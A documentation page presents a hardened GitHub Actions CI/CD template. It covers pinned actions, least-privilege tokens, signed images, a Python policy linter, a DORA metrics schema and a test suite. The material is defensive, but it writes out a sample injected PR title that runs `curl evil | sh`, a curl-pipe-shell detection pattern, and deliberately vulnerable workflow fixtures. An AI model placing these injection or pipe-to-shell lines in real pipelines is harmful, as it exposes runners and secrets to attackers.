---
sidebar_position: 2
title: "CI/CD Pipeline Template: Pinned, Least-Privilege GitHub Actions with Signed Images & DORA Metrics"
description: "A GitHub Actions pipeline for containerised services (test, build with cache, SBOM, vulnerability scan, keyless signing, staging, approved production) plus a policy linter that blocks the CI/CD mistakes behind real supply-chain incidents, and SQL for the four DORA metrics."
---

import BlueprintVerificationBadge from '@site/src/components/BlueprintVerificationBadge';
import ReadinessChecklist from '@site/src/components/ReadinessChecklist';

# CI/CD Pipeline Template

<BlueprintVerificationBadge
  blueprintId="devops-cicd-pipeline"
  lastVerifiedDate="December 2026"
  runtimeVersion="GitHub Actions + Python 3.12 policy linter + actionlint 1.7.7 + PostgreSQL 16"
  dockerStatus="Linter, actionlint and DORA metrics stack; pipeline passes both linters"
  testSuite="10 policy rules, false-positive checks, trigger parsing, DORA view math (27/27)"
  ciStatus="Passing"
/>

A CI/CD pipeline holds the keys to production: registry credentials, cloud access, and the right to ship code. Most pipelines are copied from a tutorial, and that's where the real incidents come from:

1. **Mutable action tags**: `uses: some/action@v2` runs whatever that tag points to today. A compromised maintainer account rewrote tags in a widely used action in 2025, and every pipeline using the tag leaked its secrets.
2. **Over-privileged tokens**: no `permissions:` block means the workflow token may be able to write to the repository and packages.
3. **"Pwn requests"**: `pull_request_target` runs with secrets. Checking out the PR's code there runs an attacker's code with your secrets.
4. **Script injection**: `run: echo "${{ github.event.pull_request.title }}"` lets a PR title like `"; curl evil | sh; "` execute in your runner.
5. **Long-lived cloud keys** stored as secrets, instead of short-lived OIDC credentials.
6. **Unreviewed production deploys**, unsigned images, deploying by tag instead of digest, and no record of what shipped.

This blueprint is a complete pipeline that avoids all of these, plus a **policy linter** that fails the build when a workflow reintroduces them. It runs on this site's own CI as well. Writing it found five violations in our own `ci.yml`, which are now fixed.

---

## 1. Pipeline Architecture

```mermaid
flowchart LR
    subgraph PR ["Pull request"]
        T1["test\nlint policy, vet, race tests"] --> B1["build\n(cache, no push)\nTrivy scan"]
    end
    subgraph Main ["Push to main"]
        T2["test"] --> B2["build + push by digest\nSBOM, provenance,\nTrivy, cosign sign"]
        B2 --> S["deploy-staging\nenvironment: staging\nsmoke test"]
        S --> A{"production\nenvironment:\nrequired reviewers"}
        A --> P["deploy-production\ncosign verify, deploy digest,\nsmoke test or rollback"]
    end
    P --> M[("deployments table\nDORA metrics")]
```

Every job runs with `contents: read`, and only the build job gets `packages: write` and `id-token: write`. Images are deployed by **digest**, never by mutable tag, and production verifies the Sigstore signature first.

---

## 2. Architectural Decision Record (ADR-027)

### Options considered
1. **Tutorial pipeline (tags, default permissions, one job)**: quick to write, and it carries every incident class above.
2. **A separate CD system (Argo CD, Spinnaker)**: excellent for Kubernetes GitOps, and often added later. It still needs a hardened CI to build trusted images.
3. **Hardened GitHub Actions plus an enforced policy (this blueprint)**: one system, with security properties checked on every change to the workflows themselves.

### Decision
* **Pin every action to a full commit SHA**, with the version in a comment. Let Dependabot or Renovate bump them, so updates are reviewed diffs, not silent tag moves.
* **Least-privilege tokens**: top-level `contents: read`, widened per job.
* **OIDC instead of stored credentials**: `GITHUB_TOKEN` for GHCR, and `id-token: write` for keyless signing and cloud federation. No long-lived keys in secrets.
* **Supply-chain evidence**: BuildKit provenance and an SBOM, Trivy failing on fixable HIGH/CRITICAL issues, and cosign keyless signing verified before production.
* **Deploy by digest through environments**: staging is automatic, and production needs required reviewers. Deploy jobs never cancel each other mid-rollout (`cancel-in-progress: false`).
* **Policy as code**: `ci/pipeline_lint.py` runs in the `test` job, and `actionlint` (with ShellCheck) checks syntax and embedded scripts.
* **Measure delivery**: record every production deployment and derive the four DORA metrics in SQL.

### Policy rules

| Rule | Severity | Blocks |
| :--- | :--- | :--- |
| `unpinned-action` | error | tag-hijack supply-chain attacks |
| `missing-permissions` / `broad-permissions` | error | over-privileged workflow tokens |
| `pwn-request` | error | untrusted PR code running with secrets |
| `script-injection` | error | shell injection from PR titles, bodies, branch names |
| `unprotected-production` | error | production deploys without required reviewers |
| `missing-timeout` | warning | hung jobs burning 6 hours of runner time |
| `static-cloud-credentials` | warning | long-lived cloud keys (use OIDC) |
| `secrets-inherit` | warning | reusable workflows receiving every secret |
| `curl-pipe-shell` | warning | unverified remote scripts |

---

## 3. Capacity & Sizing: Pipeline Time Budget

```text
PR feedback time    = test + build(no push) + scan           target under 10 minutes
Main to production  = test + build + push + sign + staging + approval wait + production
Runner minutes/day  = pushes/day x (sum of job durations)      (jobs run in parallel where possible)
Cache hit           = BuildKit gha cache: unchanged layers skip rebuild (dependency layers first in Dockerfile)
```

| Stage | Typical duration | Main lever |
| :--- | :--- | :--- |
| test | 2-5 min | Go build cache, parallel packages |
| build (cache hit) | 1-2 min | dependency layers before source in the Dockerfile |
| Trivy scan | 30-60 s | DB cache, `ignore-unfixed` |
| staging deploy + smoke | 2-4 min | readiness probes (see Graceful Shutdown) |

These are planning figures for a small Go service. Measure your own pipeline with the run timing GitHub records for each job.

---

## 4. Project Structure

```text
blueprints/devops-cicd-pipeline/
├── .github/workflows/pipeline.yml   # the pipeline (copy into your repository)
├── .github/workflows/preview.yml    # per-PR preview environments with teardown
├── e2e/smoke.spec.ts                # Playwright smoke tests run against each preview
├── ci/pipeline_lint.py              # policy linter, run by the pipeline's test job
├── requirements.txt                 # pyyaml
├── schema.sql                       # deployments + incidents tables, dora_metrics view
├── docker-compose.yml               # run lint + actionlint locally; metrics database
├── chaos-test.py                    # verification suite
└── README.md
```

`ci/deploy.sh`, `ci/smoke.sh` and `ci/rollback.sh` are yours to write: `kubectl set image`, `helm upgrade --atomic`, `aws ecs update-service`, or an Argo CD sync.

---

## 5. Policy Linter (`ci/pipeline_lint.py`)

```python title="ci/pipeline_lint.py"
#!/usr/bin/env python3
"""
GitHub Actions pipeline policy linter: catches the CI/CD mistakes that become security incidents.

Rules (error = fails the build, warning = reported):
  unpinned-action          error    third-party `uses:` not pinned to a 40-char commit SHA (tags can be moved)
  missing-permissions      error    no top-level `permissions:` (token defaults can be read/write on everything)
  broad-permissions        error    `permissions: write-all`
  pwn-request              error    `pull_request_target` that checks out the PR head: untrusted code with secrets
  script-injection         error    attacker-controlled `${{ github.event... }}` expanded inside `run:`
  unprotected-production   error    a job deploying to production without `environment:` (no approvals)
  missing-timeout          warning  job without `timeout-minutes` (default is 6 hours of billed runner time)
  static-cloud-credentials warning  long-lived cloud keys from secrets; prefer OIDC (`id-token: write`)
  secrets-inherit          warning  `secrets: inherit` passes every secret to a reusable workflow
  curl-pipe-shell          warning  `curl ... | sh` runs unverified code

Usage:
  python ci/pipeline_lint.py .github/workflows        # exit 1 on any error
"""

import re
import sys
from dataclasses import dataclass
from pathlib import Path

import yaml

SHA = re.compile(r"^[0-9a-f]{40}$")
UNTRUSTED = re.compile(
    r"\$\{\{\s*(github\.event\.(issue|pull_request|comment|review|review_comment|discussion|head_commit|pages|commits)"
    r"[^}]*\.(title|body|message|name|email|label|ref|default_branch|page_name)\b|github\.head_ref)[^}]*\}\}")
CLOUD_SECRETS = re.compile(r"secrets\.(AWS_SECRET_ACCESS_KEY|AWS_ACCESS_KEY_ID|GCP_SA_KEY|GOOGLE_CREDENTIALS|AZURE_CREDENTIALS|AZURE_CLIENT_SECRET)")
FIRST_PARTY_TRUSTED = ("./",)              # local actions; everything else must be pinned


@dataclass
class Finding:
    file: str
    job: str
    rule: str
    severity: str
    message: str

    def __str__(self) -> str:
        return f"{self.file}:{self.job or '-'}: {self.severity.upper()} [{self.rule}] {self.message}"


def _triggers(doc: dict) -> dict:
    # YAML 1.1 parses the bare key `on` as boolean True
    on = doc.get("on", doc.get(True, {}))
    if isinstance(on, str):
        return {on: {}}
    if isinstance(on, list):
        return {t: {} for t in on}
    return on or {}


def _is_production(env) -> bool:
    name = env.get("name", "") if isinstance(env, dict) else str(env or "")
    return bool(re.match(r"(?i)prod", name))


def lint_workflow(name: str, text: str) -> list[Finding]:
    doc = yaml.safe_load(text) or {}
    out: list[Finding] = []
    add = lambda job, rule, sev, msg: out.append(Finding(name, job, rule, sev, msg))

    perms = doc.get("permissions")
    if perms is None:
        add("", "missing-permissions", "error", "set top-level `permissions:` (for example `contents: read`)")
    elif perms == "write-all":
        add("", "broad-permissions", "error", "`write-all` gives every job write access; grant per job instead")

    triggers = _triggers(doc)
    for job_id, job in (doc.get("jobs") or {}).items():
        job = job or {}
        if job.get("permissions") == "write-all":
            add(job_id, "broad-permissions", "error", "`write-all` on a job")
        if "uses" not in job and "timeout-minutes" not in job:
            add(job_id, "missing-timeout", "warning", "add `timeout-minutes` (default is 360)")
        if job.get("secrets") == "inherit":
            add(job_id, "secrets-inherit", "warning", "pass only the secrets the called workflow needs")
        steps = job.get("steps") or []
        prod = r"(?i)(^|[^a-z])prod(uction)?([^a-z]|$)"
        deploys_prod = re.search(prod, job_id) or any(
            re.search(r"(?i)deploy", str(s.get("run", "")) + str(s.get("name", ""))) and
            re.search(prod, str(s.get("run", ""))) for s in steps)
        if deploys_prod and "environment" not in job:
            add(job_id, "unprotected-production", "error",
                "deploys to production without `environment:`; required reviewers can't be enforced")
        for i, step in enumerate(steps):
            where = f"{job_id} step {i + 1}"
            uses = step.get("uses", "")
            if uses and not uses.startswith(FIRST_PARTY_TRUSTED) and not uses.startswith("docker://"):
                ref = uses.split("@", 1)[1] if "@" in uses else ""
                if not SHA.match(ref):
                    add(job_id, "unpinned-action", "error",
                        f"{uses}: pin to a full commit SHA and keep the tag in a comment")
            run = str(step.get("run", ""))
            for m in UNTRUSTED.finditer(run):
                add(job_id, "script-injection", "error",
                    f"{where}: {m.group(0)} is attacker-controlled; pass it through `env:` and quote \"$VAR\"")
            if re.search(r"curl[^|\n]*\|\s*(sudo\s+)?(ba)?sh\b", run):
                add(job_id, "curl-pipe-shell", "warning", f"{where}: download, verify a checksum, then execute")
            if CLOUD_SECRETS.search(str(step)):
                add(job_id, "static-cloud-credentials", "warning",
                    f"{where}: long-lived cloud keys; use OIDC federation with `id-token: write`")
            if "pull_request_target" in triggers and "checkout" in uses:
                ref = str((step.get("with") or {}).get("ref", ""))
                if "head" in ref or "pull_request" in ref:
                    add(job_id, "pwn-request", "error",
                        f"{where}: pull_request_target + checkout of the PR head runs untrusted code with secrets")
    return out


def lint_dir(path: str) -> list[Finding]:
    findings: list[Finding] = []
    for f in sorted(Path(path).glob("*.y*ml")):
        findings.extend(lint_workflow(f.name, f.read_text(encoding="utf-8")))
    return findings


def main() -> int:
    target = sys.argv[1] if len(sys.argv) > 1 else ".github/workflows"
    findings = lint_dir(target)
    for f in findings:
        print(f)
    errors = sum(f.severity == "error" for f in findings)
    print(f"pipeline lint: {errors} error(s), {len(findings) - errors} warning(s)")
    return 1 if errors else 0


if __name__ == "__main__":
    sys.exit(main())
```

```text title="requirements.txt"
pyyaml>=6,<7
```

---

## 6. The Pipeline (`.github/workflows/pipeline.yml`)

```yaml title=".github/workflows/pipeline.yml"
# CI/CD for a containerised service: test -> build -> scan -> sign -> staging -> production.
# Every action is pinned to a full commit SHA (tag in the comment); update with Dependabot or Renovate.
name: pipeline

on:
  pull_request:
  push:
    branches: [main]

# Least privilege by default; jobs widen only what they need.
permissions:
  contents: read

# One run per branch: a newer push cancels an older PR run. Deploys never cancel each other.
concurrency:
  group: pipeline-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

env:
  IMAGE: ghcr.io/${{ github.repository }}

jobs:
  test:
    runs-on: ubuntu-24.04
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - uses: actions/setup-go@3041bf56c941b39c61721a86cd11f3bb1338122a # v5.2.0
        with:
          go-version-file: go.mod
      - name: Lint pipeline policy
        run: pip install -q pyyaml && python ci/pipeline_lint.py .github/workflows
      - name: Vet and test
        run: |
          go vet ./...
          go test -race -count=1 -coverprofile=coverage.out ./...
      - name: Coverage summary
        run: go tool cover -func=coverage.out | tail -1 >> "$GITHUB_STEP_SUMMARY"

  build:
    needs: test
    runs-on: ubuntu-24.04
    timeout-minutes: 20
    permissions:
      contents: read
      packages: write          # push to GHCR with the workflow token: no registry password stored
      id-token: write          # keyless signing with Sigstore (OIDC)
    outputs:
      digest: ${{ steps.push.outputs.digest }}
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - uses: docker/setup-buildx-action@6524bf65af31da8d45b59e8c27de4bd072b392f5 # v3.8.0
      - uses: docker/metadata-action@369eb591f429131d6889c46b94e711f089e6ca96 # v5.6.1
        id: meta
        with:
          images: ${{ env.IMAGE }}
          tags: |
            type=sha,format=long
            type=ref,event=pr
            type=raw,value=main,enable=${{ github.ref == 'refs/heads/main' }}
      - uses: docker/login-action@9780b0c442fbb1117ed29e0efdff1e18412f7567 # v3.3.0
        if: github.event_name == 'push'
        with:
          registry: ghcr.io
          username: ${{ github.actor }}
          password: ${{ secrets.GITHUB_TOKEN }}
      - name: Build (and push on main)
        id: push
        uses: docker/build-push-action@48aba3b46d1b1fec4febb7c5d0c644b249a11355 # v6.10.0
        with:
          context: .
          push: ${{ github.event_name == 'push' }}
          load: ${{ github.event_name == 'pull_request' }}
          tags: ${{ steps.meta.outputs.tags }}
          labels: ${{ steps.meta.outputs.labels }}
          cache-from: type=gha
          cache-to: type=gha,mode=max
          provenance: mode=max
          sbom: true
      - name: Scan image (fail on fixable HIGH/CRITICAL)
        uses: aquasecurity/trivy-action@b6643a29fecd7f34b3597bc6acb0a98b03d33ff8 # v0.33.1
        with:
          image-ref: ${{ env.IMAGE }}:sha-${{ github.sha }}
          severity: HIGH,CRITICAL
          ignore-unfixed: true
          exit-code: "1"
      - name: SBOM artifact
        uses: anchore/sbom-action@df80a981bc6edbc4e220a492d3cbe9f5547a6e75 # v0.17.9
        with:
          image: ${{ env.IMAGE }}:sha-${{ github.sha }}
          format: spdx-json
      - uses: sigstore/cosign-installer@dc72c7d5c4d10cd6bcb8cf6e3fd625a9e5e537da # v3.7.0
        if: github.event_name == 'push'
      - name: Sign image by digest (keyless)
        if: github.event_name == 'push'
        env:
          DIGEST: ${{ steps.push.outputs.digest }}
        run: cosign sign --yes "${IMAGE}@${DIGEST}"

  deploy-staging:
    if: github.event_name == 'push' && github.ref == 'refs/heads/main'
    needs: build
    runs-on: ubuntu-24.04
    timeout-minutes: 15
    environment:
      name: staging
      url: https://staging.example.com
    concurrency:
      group: deploy-staging
      cancel-in-progress: false
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - name: Deploy by digest
        env:
          DIGEST: ${{ needs.build.outputs.digest }}
        run: ./ci/deploy.sh staging "${IMAGE}@${DIGEST}"
      - name: Smoke test
        run: ./ci/smoke.sh https://staging.example.com

  deploy-production:
    needs: [build, deploy-staging]
    runs-on: ubuntu-24.04
    timeout-minutes: 20
    environment:
      name: production         # required reviewers + wait timer are configured on this environment
      url: https://app.example.com
    concurrency:
      group: deploy-production
      cancel-in-progress: false
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - uses: sigstore/cosign-installer@dc72c7d5c4d10cd6bcb8cf6e3fd625a9e5e537da # v3.7.0
      - name: Verify signature before deploying
        env:
          DIGEST: ${{ needs.build.outputs.digest }}
        run: |
          cosign verify "${IMAGE}@${DIGEST}" \
            --certificate-identity-regexp "^https://github.com/${GITHUB_REPOSITORY}/" \
            --certificate-oidc-issuer https://token.actions.githubusercontent.com
      - name: Deploy by digest
        env:
          DIGEST: ${{ needs.build.outputs.digest }}
        run: ./ci/deploy.sh production "${IMAGE}@${DIGEST}"
      - name: Smoke test (rolls back on failure)
        env:
          DIGEST: ${{ needs.build.outputs.digest }}
        run: ./ci/smoke.sh https://app.example.com || { ./ci/rollback.sh production; exit 1; }
```

---

## 6.1 Preview Environments per Pull Request (`.github/workflows/preview.yml`)

Every same-repository pull request gets its own environment at `pr-<number>.preview.example.com`, with its own **database branch** (copy-on-write, for example Neon or a Postgres template clone). Playwright smoke tests run against it, and everything is torn down when the PR closes. Fork PRs never deploy: they receive no secrets and run untrusted code.

```yaml title=".github/workflows/preview.yml"
# Ephemeral preview environment per pull request: build, deploy to pr-<n>, browser smoke test,
# and tear everything down (including the database branch) when the PR closes.
name: preview

on:
  pull_request:
    types: [opened, synchronize, reopened, closed]

permissions:
  contents: read

# One deployment per PR at a time; a newer push waits instead of cancelling a half-done deploy.
concurrency:
  group: preview-${{ github.event.pull_request.number }}
  cancel-in-progress: false

env:
  IMAGE: ghcr.io/${{ github.repository }}
  PR: ${{ github.event.pull_request.number }}

jobs:
  deploy:
    # Same-repository PRs only: fork PRs get no secrets and must never deploy with ours.
    if: github.event.action != 'closed' && github.event.pull_request.head.repo.full_name == github.repository
    runs-on: ubuntu-24.04
    timeout-minutes: 20
    permissions:
      contents: read
      packages: write
    environment:
      name: preview
      url: https://pr-${{ github.event.pull_request.number }}.preview.example.com
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - uses: docker/setup-buildx-action@6524bf65af31da8d45b59e8c27de4bd072b392f5 # v3.8.0
      - uses: docker/login-action@9780b0c442fbb1117ed29e0efdff1e18412f7567 # v3.3.0
        with:
          registry: ghcr.io
          username: ${{ github.actor }}
          password: ${{ secrets.GITHUB_TOKEN }}
      - name: Build and push the PR image
        id: push
        uses: docker/build-push-action@48aba3b46d1b1fec4febb7c5d0c644b249a11355 # v6.10.0
        with:
          context: .
          push: true
          tags: ${{ env.IMAGE }}:pr-${{ github.event.pull_request.number }}
          cache-from: type=gha
          cache-to: type=gha,mode=max
      - name: Database branch for this PR (copy-on-write, seconds to create)
        run: ./ci/db-branch.sh create "pr-${PR}"
      - name: Deploy preview by digest
        env:
          DIGEST: ${{ steps.push.outputs.digest }}
        run: ./ci/deploy.sh "preview-pr-${PR}" "${IMAGE}@${DIGEST}"
      - uses: actions/setup-node@39370e3970a6d050c480ffad4ff0ed4d3fdee5af # v4.1.0
        with:
          node-version: 22
      - name: Browser smoke tests against the preview
        env:
          BASE_URL: https://pr-${{ github.event.pull_request.number }}.preview.example.com
        run: |
          npm ci
          npx playwright install --with-deps chromium
          npx playwright test e2e/smoke.spec.ts

  teardown:
    if: github.event.action == 'closed' && github.event.pull_request.head.repo.full_name == github.repository
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    environment:
      name: preview
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - name: Destroy the preview and its database branch
        run: |
          ./ci/deploy.sh destroy "preview-pr-${PR}"
          ./ci/db-branch.sh delete "pr-${PR}"
```

```typescript title="e2e/smoke.spec.ts"
import { test, expect } from '@playwright/test';

// Runs against the PR's preview environment (BASE_URL set by preview.yml).
const BASE_URL = process.env.BASE_URL ?? 'http://localhost:3000';

test('home page renders without console errors', async ({ page }) => {
  const errors: string[] = [];
  page.on('console', (msg) => { if (msg.type() === 'error') errors.push(msg.text()); });
  const response = await page.goto(BASE_URL);
  expect(response?.status()).toBe(200);
  await expect(page).toHaveTitle(/.+/);
  expect(errors).toEqual([]);
});

test('health endpoint is ready', async ({ request }) => {
  const res = await request.get(`${BASE_URL}/healthz`);
  expect(res.ok()).toBeTruthy();
});
```

Like the main pipeline, `preview.yml` passes the policy linter and `actionlint` (both run in the verification suite). The deploy, teardown and database-branch scripts are yours (`ci/deploy.sh`, `ci/db-branch.sh`), so the end-to-end preview flow isn't exercised here.

---

## 7. Delivery Metrics Schema (`schema.sql`)

```sql
-- Delivery metrics (the four DORA keys) from pipeline events.
-- The deploy job inserts one row per deployment; incidents come from your incident tool.
CREATE TABLE deployments (
    id            BIGINT      GENERATED ALWAYS AS IDENTITY PRIMARY KEY,
    service       TEXT        NOT NULL,
    environment   TEXT        NOT NULL CHECK (environment IN ('staging', 'production')),
    commit_sha    TEXT        NOT NULL,
    committed_at  TIMESTAMPTZ NOT NULL,              -- oldest commit in this deploy (lead time starts here)
    started_at    TIMESTAMPTZ NOT NULL,
    finished_at   TIMESTAMPTZ NOT NULL,
    status        TEXT        NOT NULL CHECK (status IN ('success', 'failed', 'rolled_back'))
);
CREATE INDEX idx_deployments_service_time ON deployments (service, environment, finished_at DESC);

CREATE TABLE incidents (
    id             BIGINT      GENERATED ALWAYS AS IDENTITY PRIMARY KEY,
    service        TEXT        NOT NULL,
    deployment_id  BIGINT      REFERENCES deployments (id),   -- the deploy that caused it, if known
    opened_at      TIMESTAMPTZ NOT NULL,
    resolved_at    TIMESTAMPTZ
);

-- Last 30 days, production only, per service.
CREATE VIEW dora_metrics AS
WITH d AS (
    SELECT * FROM deployments
    WHERE environment = 'production' AND finished_at > now() - interval '30 days'
), failed AS (
    SELECT d.id FROM d
    WHERE d.status <> 'success' OR EXISTS (SELECT 1 FROM incidents i WHERE i.deployment_id = d.id)
)
SELECT
    d.service,
    round(count(*) FILTER (WHERE d.status = 'success') / 30.0, 2)                    AS deploys_per_day,
    percentile_cont(0.5) WITHIN GROUP (ORDER BY extract(epoch FROM d.finished_at - d.committed_at) / 3600)
        FILTER (WHERE d.status = 'success')                                           AS lead_time_hours_p50,
    round(100.0 * count(*) FILTER (WHERE d.id IN (SELECT id FROM failed)) / count(*), 1) AS change_failure_pct,
    (SELECT percentile_cont(0.5) WITHIN GROUP (ORDER BY extract(epoch FROM i.resolved_at - i.opened_at) / 60)
     FROM incidents i
     WHERE i.service = d.service AND i.resolved_at IS NOT NULL AND i.opened_at > now() - interval '30 days')
                                                                                      AS time_to_restore_minutes_p50
FROM d
GROUP BY d.service;

-- Recording a deployment from the pipeline (after the smoke test):
-- psql "$METRICS_DATABASE_URL" -c "INSERT INTO deployments (service, environment, commit_sha, committed_at, started_at, finished_at, status)
--   VALUES ('api', 'production', '$GITHUB_SHA', '$FIRST_COMMIT_AT', '$STARTED_AT', now(), 'success')"
```

---

## 8. Local Stack (`docker-compose.yml`)

```yaml
# Run the pipeline's policy checks locally, plus a metrics database for the DORA views.
services:
  # Policy linter over .github/workflows: docker compose run --rm pipeline-lint
  pipeline-lint:
    image: python:3.12-slim
    working_dir: /repo
    profiles: ["lint"]
    volumes:
      - ./:/repo:ro
    command: sh -c "pip install --no-cache-dir -q -r requirements.txt && python ci/pipeline_lint.py .github/workflows"

  # Syntax, expressions and embedded shell (ShellCheck) of every workflow
  actionlint:
    image: rhysd/actionlint:1.7.7
    working_dir: /repo
    profiles: ["lint"]
    volumes:
      - ./:/repo:ro
    command: ["-no-color", ".github/workflows/pipeline.yml", ".github/workflows/preview.yml"]   # list each workflow (no git repo needed)

  dora-postgres:
    image: postgres:16-alpine
    container_name: dora-postgres
    ports:
      - "5432:5432"
    environment:
      POSTGRES_USER: dora
      POSTGRES_PASSWORD: dora
      POSTGRES_DB: dora
    volumes:
      - ./schema.sql:/docker-entrypoint-initdb.d/01_schema.sql:ro
    healthcheck:
      test: ["CMD-SHELL", "pg_isready -U dora -d dora"]
      interval: 5s
      timeout: 3s
      retries: 10

  # Full verification, including the DORA view: docker compose --profile verify up pipeline-verify
  pipeline-verify:
    image: python:3.12-slim
    working_dir: /repo
    profiles: ["verify"]
    environment:
      DATABASE_URL: postgresql://dora:dora@dora-postgres:5432/dora
      PYTHONUNBUFFERED: "1"
    volumes:
      - ./:/repo:ro
    command: sh -c "pip install --no-cache-dir -q -r requirements.txt 'psycopg[binary]>=3.2,<4' && python chaos-test.py"
    depends_on:
      dora-postgres:
        condition: service_healthy
```

---

## 9. Verification Suite (`chaos-test.py`)

```python
#!/usr/bin/env python3
"""
Chaos & verification suite for the CI/CD pipeline template.

Offline (PyYAML):
   1. The shipped workflows pass every policy rule
   2. Each rule fires on a minimal vulnerable workflow
   3. No false positives on the safe versions of the same patterns
   4. Trigger parsing handles `on:` as a key, a string and a list (YAML 1.1 reads `on` as True)
   5. The CLI exits 1 when there are errors, 0 when there are only warnings

With DATABASE_URL: 6. the DORA view computes the four metrics from seeded deployments and incidents.

Usage:
  python chaos-test.py
  DATABASE_URL=postgresql://dora:dora@localhost:5432/dora python chaos-test.py
"""

import os
import subprocess
import sys
import tempfile
import textwrap
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent / "ci"))
from pipeline_lint import lint_dir, lint_workflow  # noqa: E402

PASSED: list[str] = []
PIN = "11bd71901bbe5b1630ceea73d27597364c9af683"


def check(name: str, ok: bool, detail: str = "") -> None:
    if not ok:
        raise AssertionError(f"FAILED: {name} {detail}")
    PASSED.append(name)
    print(f"  ✔ {name}{(' - ' + detail) if detail else ''}")


def rules(yaml_text: str) -> set[str]:
    return {f.rule for f in lint_workflow("t.yml", textwrap.dedent(yaml_text))}


SAFE_HEAD = f"""
on: push
permissions:
  contents: read
jobs:
  build:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@{PIN} # v4.2.2
"""

VULNERABLE = {
    "unpinned-action": SAFE_HEAD + "      - uses: some-org/deploy-action@v2\n",
    "missing-permissions": SAFE_HEAD.replace("permissions:\n  contents: read\n", ""),
    "broad-permissions": SAFE_HEAD.replace("permissions:\n  contents: read", "permissions: write-all"),
    "script-injection": SAFE_HEAD + '      - run: |\n          echo "Title: ${{ github.event.pull_request.title }}"\n',
    "missing-timeout": SAFE_HEAD.replace("    timeout-minutes: 10\n", ""),
    "curl-pipe-shell": SAFE_HEAD + "      - run: curl -fsSL https://get.example.com/install.sh | sh\n",
    "static-cloud-credentials": SAFE_HEAD + "      - run: aws s3 ls\n        env:\n          AWS_SECRET_ACCESS_KEY: ${{ secrets.AWS_SECRET_ACCESS_KEY }}\n",
    "unprotected-production": SAFE_HEAD.replace("  build:", "  deploy-production:"),
    "secrets-inherit": SAFE_HEAD + "  call:\n    uses: ./.github/workflows/reusable.yml\n    secrets: inherit\n",
    "pwn-request": f"""
on: pull_request_target
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@{PIN} # v4.2.2
        with:
          ref: ${{{{ github.event.pull_request.head.sha }}}}
      - run: npm test
""",
}

SAFE = {
    "pinned third-party action": SAFE_HEAD + f"      - uses: some-org/deploy-action@{PIN} # v2.1.0\n",
    "local action": SAFE_HEAD + "      - uses: ./.github/actions/setup\n",
    "untrusted value passed through env": SAFE_HEAD + '      - run: |\n          echo "Title: $TITLE"\n        env:\n          TITLE: ${{ github.event.pull_request.title }}\n',
    "trusted context in run": SAFE_HEAD + '      - run: echo "${{ github.sha }} ${{ github.run_id }}"\n',
    "production with environment": SAFE_HEAD.replace("  build:", "  deploy-production:\n    environment: production"),
    "job named product-report": SAFE_HEAD.replace("  build:", "  product-report:"),
    "pull_request_target without checking out the PR": VULNERABLE["pwn-request"].replace(
        "        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n", "").replace("      - run: npm test\n", "      - run: echo label\n"),
}


def test_shipped_pipeline():
    print("\n▶ 1. Shipped pipeline")
    findings = lint_dir(Path(__file__).parent / ".github" / "workflows")
    check("shipped workflows (pipeline.yml, preview.yml) pass every rule", findings == [], "; ".join(map(str, findings)))


def test_rules_fire():
    print("\n▶ 2. Each rule catches its vulnerability")
    for rule, wf in VULNERABLE.items():
        found = rules(wf)
        check(f"{rule}", rule in found, str(sorted(found)))


def test_no_false_positives():
    print("\n▶ 3. Safe patterns pass")
    for name, wf in SAFE.items():
        found = rules(wf)
        check(f"{name}", found == set(), str(sorted(found)))


def test_trigger_shapes():
    print("\n▶ 4. Trigger parsing")
    for shape in ("on: pull_request_target", "on: [push, pull_request_target]",
                  "on:\n  pull_request_target:\n    types: [opened]"):
        wf = VULNERABLE["pwn-request"].replace("on: pull_request_target", shape)
        check(f"pwn-request found with `{shape.splitlines()[0]}...`", "pwn-request" in rules(wf))


def test_cli_exit_codes():
    print("\n▶ 5. CLI exit codes")
    script = Path(__file__).parent / "ci" / "pipeline_lint.py"
    with tempfile.TemporaryDirectory() as d:
        Path(d, "bad.yml").write_text(VULNERABLE["unpinned-action"], encoding="utf-8")
        bad = subprocess.run([sys.executable, str(script), d], capture_output=True, text=True)
        Path(d, "bad.yml").write_text(VULNERABLE["missing-timeout"], encoding="utf-8")
        warn = subprocess.run([sys.executable, str(script), d], capture_output=True, text=True)
    check("errors exit 1 (fails the build)", bad.returncode == 1 and "unpinned-action" in bad.stdout)
    check("warnings only exit 0", warn.returncode == 0 and "missing-timeout" in warn.stdout)


def test_dora(dsn: str):
    import psycopg
    print("\n▶ 6. DORA metrics view")
    with psycopg.connect(dsn, autocommit=True) as conn:
        svc = f"svc-{os.getpid()}"
        # 10 production deploys over 10 days: lead times 1..10 h, 2 failures, 1 incident (45 min to restore)
        for i in range(10):
            status = "rolled_back" if i in (3, 7) else "success"
            conn.execute(
                "INSERT INTO deployments (service, environment, commit_sha, committed_at, started_at, finished_at, status) "
                "VALUES (%s, 'production', %s, now() - make_interval(days => %s, hours => %s), "
                "now() - make_interval(days => %s, mins => 10), now() - make_interval(days => %s), %s)",
                (svc, f"sha{i}", i, i + 1, i, i, status))
        dep = conn.execute("SELECT id FROM deployments WHERE service = %s AND commit_sha = 'sha5'", (svc,)).fetchone()[0]
        conn.execute("INSERT INTO incidents (service, deployment_id, opened_at, resolved_at) "
                     "VALUES (%s, %s, now() - interval '2 days', now() - interval '2 days' + interval '45 minutes')", (svc, dep))
        row = conn.execute("SELECT deploys_per_day, lead_time_hours_p50, change_failure_pct, time_to_restore_minutes_p50 "
                           "FROM dora_metrics WHERE service = %s", (svc,)).fetchone()
    freq, lead, cfr, mttr = float(row[0]), float(row[1]), float(row[2]), float(row[3])
    # successful deploys have lead times 1,2,3,5,6,7,9,10 h (i=3 and i=7 rolled back) -> median 5.5 h
